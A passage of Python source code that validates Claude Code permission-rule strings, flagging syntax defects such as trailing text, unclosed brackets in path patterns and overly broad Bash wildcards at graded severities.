    method name so a caller can do ``getattr(report, severity)(message, ...)``.
    An empty list means no defect detected. Never raises: a non-string or
    unparseable rule yields no finding — fail-safe, since a missed advisory
    is far cheaper than a fabricated one.

    Checks implemented (severity discipline: WARNING never blocks
    ``--strict``; MAJOR is used ONLY where Claude Code itself now REJECTS
    the rule — never an invented gate):

    1. MAJOR — text after the closing paren (``Bash(ls) x``): CC v2.1.260
       now reports this as an invalid setting instead of silently ignoring it.
    2. MAJOR — an unclosed ``[`` in a ``Read``/``Edit``/``Write``/
       ``MultiEdit``/``Glob`` path pattern: uncompilable, and the rule
       silently narrows to its literal path instead of erroring.
    3. WARNING — a ``Bash(...)`` rule with a bare ``*`` before the rest of
       the command: also matches inserted options and auto-approves them.
    4. WARNING — a Windows-style path specifier where ``\\(``/``\\)`` reads
       as an escaped parenthesis rather than a path separator.
    5. INFO — a ``Read``/``Edit``/``Write``/``MultiEdit``/``Glob`` path
       specifier containing parentheses: pre-2.1.260 such a rule was
       silently dropped as invalid; it is now honored correctly. Advisory
       only — the fix already shipped upstream.
    """
    findings: list[tuple[str, str]] = []
    if not isinstance(value, str):
        return findings

    tool = _match_permission_rule_tool(value)
    if tool is None:
        return findings

    split = _extract_permission_rule_specifier(value, tool)
    if split is None:
        return findings
    specifier, trailing = split

    # Rule 1.
    trailing_stripped = trailing[1:] if trailing.startswith("*") else trailing
    trailing_stripped = trailing_stripped.strip()
    if trailing_stripped:
        findings.append(
            (
                "major",
                f"Permission rule {value!r} has text after the closing parenthesis "
                f"({trailing_stripped!r}) — Claude Code v2.1.260+ reports this as an "
                "invalid setting instead of silently ignoring the extra text. Remove "
                "the trailing text or fix the rule syntax.",
            )
        )

    # Rule 4 (checked before rule 5 so a Windows escaped-paren rule reports
    # its more specific explanation instead of also drawing the generic
    # "parens in path" advisory for the same characters).
    windows_hit = _rule_has_windows_escaped_paren(specifier)
    if windows_hit:
        findings.append(
            (
                "warning",
                f"Permission rule {value!r} has a Windows-style path where "
                "'\\(' or '\\)' reads as an escaped parenthesis rather than a path "
                "separator. Use forward slashes instead (e.g. "
                "'C:/dir/(name)/**') for an unambiguous rule.",
            )
        )

    if tool in _PATH_SPECIFIER_TOOLS:
        # Rule 2.
        if _has_unclosed_bracket(specifier):
            findings.append(
                (
                    "major",
                    f"Permission rule {value!r} has an unclosed '[' in its path "
                    "pattern — an uncompilable regular expression. Since Claude "
                    "Code v2.1.260 such a rule silently narrows to guarding only "
                    "its literal path instead of the glob you intended; fix the "
                    "bracket to get the coverage you meant.",
                )
            )
        # Rule 5.
        if not windows_hit and ("(" in specifier or ")" in specifier):
            findings.append(
                (
                    "info",
                    f"Permission rule {value!r} has parentheses inside its path "
                    "pattern. Before Claude Code v2.1.260 such a rule was silently "
                    "dropped as invalid; it is now honored correctly — informational "
                    "only, no action needed.",
                )
            )

    # Rule 3.
    if tool == "Bash" and _has_wildcard_before_subcommand(specifier):
        findings.append(
            (
                "warning",
                f"Permission rule {value!r} has a wildcard before the rest of the "
                "command, so it also matches any options inserted at that position "
                "and approves them without a prompt.",
            )
        )

    return findings
